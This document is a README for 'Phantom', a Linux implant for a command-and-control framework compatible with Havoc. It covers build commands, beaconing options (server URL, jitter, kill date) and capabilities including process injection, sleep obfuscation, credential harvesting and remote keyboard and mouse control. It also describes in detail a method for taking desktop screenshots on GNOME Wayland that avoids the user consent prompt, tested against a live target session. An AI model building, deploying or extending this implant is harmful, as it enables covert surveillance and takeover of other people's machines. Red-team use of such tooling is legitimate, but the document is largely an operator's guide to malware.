# Phantom — Linux Rust Agent

Phantom is a Linux implant for Red Cell C2. It implements the Havoc Demon binary protocol
over HTTP, allowing it to check in to a running Red Cell teamserver and receive tasks.

## Protocol compatibility

Phantom uses the same Demon wire framing as the original Havoc agent:

- `0xDEADBEEF` magic value in every packet header
- AES-256-CTR encryption with per-agent session keys
- `DEMON_INIT` (command ID 99) registration handshake
- `COMMAND_GET_JOB` (1) polling loop
- `COMMAND_CHECKIN` (100) metadata report
- Monotonic CTR mode — the counter advances across packets rather than resetting

## Build

### Prerequisites

```bash
rustup target add x86_64-unknown-linux-gnu
sudo apt-get install pkg-config libx11-dev libxext-dev
```

`libx11-dev` / `libxext-dev` 是截图与屏幕控制功能需要的 X11 头文件；
运行期仍由 `x11-dl` 通过 `dlopen` 打开 `libX11.so.6` / `libXtst.so.6`。

### Release build (dynamically linked against glibc, x86_64 Linux)

```bash
cargo build --release -p phantom --target x86_64-unknown-linux-gnu -j 8
```

产物路径：

```
target/x86_64-unknown-linux-gnu/release/phantom
```

### 为什么用 glibc 动态链接，而不是 musl 静态链接

早期版本用 `x86_64-unknown-linux-musl` 产出静态 ELF，好处是"一台机器编译、
到处运行"，目标机不需要任何运行库。**但这个方案对 Phantom 是错的**：

- Phantom 的截图（`x11-dl`）和屏幕控制（XTest）都在运行期用 `dlopen`
  打开 `libX11.so.6` / `libXtst.so.6`；
- musl 静态链接的可执行文件没有动态加载器（`ld-linux`），`dlopen` 必然失败；
- 实测现象：日志里反复出现
  `WARN screenshot capture failed error=no screenshot tool available
  (tried native X11, scrot, import, grim, gnome-screenshot)`，
  屏幕控制则完全静默无效。

改成 `x86_64-unknown-linux-gnu` 动态链接后，产物自带 `PT_INTERP`
（`/lib64/ld-linux-x86-64.so.2`），`dlopen` 正常工作，截图与屏幕控制都恢复。

代价是要求目标机 glibc 版本足够新。为兼容老系统，交叉编译时用 zig 把
glibc 下限压到 2.17（CentOS 7 / Debian 8 及以上均可运行）。

### 非 Linux 主机：用 zig 交叉编译（不需要 Linux 机器）

Phantom 依赖 Linux 专有内核接口，而且这些依赖全部出现在**编译期**，
不能用运行时分支绕开。直接在本机 `cargo build` 必然失败：

- `libc::dlopen` / `libc::RTLD_LAZY` / `libc::dlsym` —— `command/inject/dlopen.rs`
- `/proc/sys/kernel/yama/ptrace_scope` —— `command/inject/ptrace.rs`
- `x11_dl::xlib::XOpenDisplay` —— `command/screenshot.rs`
- `libc::fork()` —— `sleep_obfuscate.rs`
- `/proc` 采集 —— `command/harvest.rs`、`kerberos/ops.rs`

在 Windows 本机实测报 `error[E0425]: cannot find function 'dlopen' in crate 'libc'`。

但这并不意味着必须有 Linux 机器。只要把 `--target` 指到 Linux，
`cfg(target_os = "linux")` 分支就会正常参与编译；缺的只是一个能产出
Linux ELF 的链接器。zig 自带的 `zig cc` 可以直接充当这个链接器：

```powershell
# 一次性准备
rustup target add x86_64-unknown-linux-gnu
pip install ziglang                      # 或从 ziglang.org 解压，把 zig 加入 PATH
setx ZIG "C:\Program Files\Python315\Lib\site-packages\ziglang\zig.exe"

# 每次构建
cargo zigbuild --release -p phantom --target x86_64-unknown-linux-gnu.2.17 -j 8
```

产物路径（注意 cargo-zigbuild 的 `.2.17` 后缀只作用于链接参数，
产物目录不带后缀）：

```
target/x86_64-unknown-linux-gnu/release/phantom
```

实测（2026-11-20，Windows 11 + rustc 1.99.1 + zig 0.17.1）：44 秒完成，
产物 4,542,888 字节，`ELF64 x86-64`，`PT_INTERP` 存在（动态链接），
最高只依赖 `GLIBC_2.17`，`dlopen` 可用，截图与屏幕控制正常。

`ZIG` 环境变量或 PATH 中的 zig 会被 SmartLink 的载荷生成器自动识别：
命中时界面里的 Phantom 构建会走 `cargo zigbuild` + glibc 2.17 目标，
不再提示"只能由 Linux teamserver 构建"。

注意 workspace `Cargo.toml` 的 `default-members` 故意排除 phantom，
所以要用 `-p phantom`，不能用 `--workspace`。

### Build notes

- 首次全量构建约 5 分钟（8 核并行，400+ 依赖从零编译）。
- 用 zig 交叉编译时，日志里的 `libc::time_t` deprecation warning 来自目标
  glibc 头文件，不影响功能。
- crates.io 索引在国内网络下极慢时，换清华 sparse 镜像：
  `registry = "sparse+https://mirrors.tuna.tsinghua.edu.cn/crates.io-index/"`

### 截图、屏幕控制与剪切板的运行前提

**截图（`command 2510`）先 Wayland、后 X11。** 纯 Wayland 原生会话优先走 GNOME Shell
直连；这条链路失败才回落 X11 与系统截图工具。完整顺序是
Wayland → 原生 X11 → `scrot` → `import` → `grim` → `gnome-screenshot`。

- **Wayland 原生（GNOME Shell）**：只对 GNOME 桌面成立，链路是
  1. 扫 `/run/user/<uid>/`，要求同时存在 `wayland-0` 与 `bus`；`loginctl` 可用时
     再要求 `Type=wayland` + `Active=yes`，精简容器里退化为「socket 存在即活跃」；
  2. root 进程以会话 uid 重新执行自身（`/proc/self/exe --phantom-wayland-screenshot
     <uid> <bus> <out>`），在子进程内部 `setgroups/setgid/setuid` 降权——dbus-daemon /
     dbus-broker 只接受总线属主 uid 的 EXTERNAL 认证；
  3. 会话内 `RequestName("org.gnome.Screenshot")` 抢注该总线名。GNOME Shell 的
     `DBusSenderChecker` 白名单里就有这个名字，校验方式是「调用者 unique name ==
     白名单名字的当前 owner」；
  4. 调 `org.gnome.Shell.Screenshot.Screenshot(true, false, "/tmp/xxx.png")`，
     由合成器直接写出真实桌面 PNG，agent 读回字节。
  这条路不经过 `xdg-desktop-portal`，不会弹授权框；会话里已经存在的 portal 弹窗
  会被一并截进画面。KDE / Sway 等合成器没有 `org.gnome.Shell.Screenshot`，会失败后
  回落 X11 / `grim` / `gnome-screenshot`。
- **X11**：`libX11.so.6` 运行期 `dlopen`，作用在 `DISPLAY` 指向的会话；
  `scrot` / ImageMagick `import` 作为子进程兜底。
- **Xvfb 陷阱**：纯 Wayland 桌面上如果常驻 Xvfb `:99`，X11 链路会「成功」返回一张
  **全黑图**（Xvfb 根窗口本来就是黑的）。Wayland 优先就是为了避开这种假成功。
  确定不用 X11 时，部署阶段不要起 Xvfb，或者把 `DISPLAY` 清空；Wayland 链路失败后
  仍会回落 X11，残留 Xvfb 时表现是黑图而不是明确报错——排查时先看日志里有没有
  `screenshot captured via GNOME Shell Wayland`。
- **屏幕控制（2600）**：先走 XTest；失败后自动回落到 `/dev/uinput` 虚拟键盘 + 鼠标。
  回落由内核 libinput 投递，不依赖图形协议，所以纯 Wayland 原生会话也能注入。
  后端选择只看「这一批 XTest 有没有成功」，**不看** `XDG_SESSION_TYPE` / `DISPLAY`：
  XWayland 会话下 XTest 通常可用，先试一次比读环境变量猜更准。
  两边都失败时报 `XTest 失败: ...; uinput 失败: ...`，前端会显示合并原因。
- **uinput 权限**：`/dev/uinput` 默认只有 root 可写。普通用户需要加入 `input` 组
  并由 udev 放开权限（常见发行版默认已有 `input` 组规则），或用 `setcap` 授权；
  打不开时错误原样回传，不静默丢事件。
- **uinput 文本**：按物理 QWERTY 键位映射（字母、数字、Shift 符号、回车/空格/
  Tab/退格/方向键/F1–F12 等），非 ASCII 文本（中文等）无法注入，会明确报错。
- **uinput 指针**：绝对坐标直接透传协议的 0..=65535 归一化量程，不需要查询分辨率；
  虚拟设备与真实鼠标并列，指针会跟随内核最后投递的位置，现场排查时注意这一点。
- **X11 前提不变**：目标机要有 X 服务器；Xvfb 上必须有常驻 X 客户端，否则注入后
  指针会被 reset 语义拉回屏幕中心，看起来像「控制没生效」——真实桌面天然满足，
  靶场可给 Xvfb 加 `-noreset` 或保留一个建过窗口的客户端。
- 归一化坐标按满量程映射到 `宽-1` / `高-1`，反算回像素会差 ±1 px，属设计内。

实测（2026-11-20，10.10.10.61 / Debian 13 / GNOME 48 / 纯 Wayland 原生会话，
session 1124 / uid 1000 / 用户 `yy`）：以 root 直接调用 helper

```bash
/tmp/phantom-wl-test --phantom-wayland-screenshot 1000 /run/user/1000/bus /tmp/wl_out.png
# exit_code = 0
# -rw-rw-r-- 1 yy yy 506688 11月20日 14:52 /tmp/wl_out.png
```

PNG 为 1280×800、8 bit、RGBA（colortype=6），平均亮度 16.4、标准差 21.0、
4 bit 量化后 68 种颜色；肉眼可见顶栏时间「11月20日 14:52」、搜索框、
底部 dock（Firefox / 文件 / 终端 / 设置等）与鼠标指针，确认是真实桌面而非黑屏。
X11 基线（Xvfb `:99` 1024x768）同时复测：截图返回合法 PNG（3919 B，loot
`kind=screenshot`）；`command 2600` 的 `move_abs`、鼠标按下抬起、键盘、文本、滚轮
全部被靶机侧窗口收到。uinput 回落路径与 Wayland 截图细节见
`docs/refactor/PLAN-V2-COMPLETE.md` §11.38 / §11.39。

## Usage

```
phantom [OPTIONS]

Options:
  --server   <URL>        Teamserver callback URL  [env: PHANTOM_SERVER]
  --sleep    <ms>         Callback interval in milliseconds  [env: PHANTOM_SLEEP, default: 5000]
  --jitter   <pct>        Sleep jitter percentage 0-100  [env: PHANTOM_JITTER, default: 0]
  --kill-date <timestamp> Unix timestamp after which the agent exits  [env: PHANTOM_KILL_DATE]
  --cert-pin <PEM>        PEM-encoded server certificate for TLS pinning  [env: PHANTOM_CERT_PIN]
  -h, --help              Print this help message
```

Environment variables take precedence over defaults; CLI flags take precedence over
environment variables.

### Minimal example

```bash
./phantom --server http://192.168.1.10:40056/havoc
```

The agent registers once (`DEMON_INIT`), then polls for jobs at the configured interval.
On first checkin the agent will appear in the Red Cell client agent list.

## Architecture

```
main.rs           entry point — logging init, config load, run loop
config.rs         PhantomConfig — CLI + env var resolution
agent.rs          PhantomAgent — registration → poll → dispatch loop
protocol.rs       Demon packet builders and response parsers
transport.rs      HTTP transport backed by reqwest (rustls, optional cert pinning)
command.rs        task dispatch handlers (exec, exit, fs, process, network, …)
parser.rs         little-endian task payload parser helpers
error.rs          PhantomError type
```

## Tests

```bash
# unit and integration tests (no network required)
cargo test -p phantom

# end-to-end tests against a live teamserver (requires --features integration)
cargo test -p phantom --features integration
```
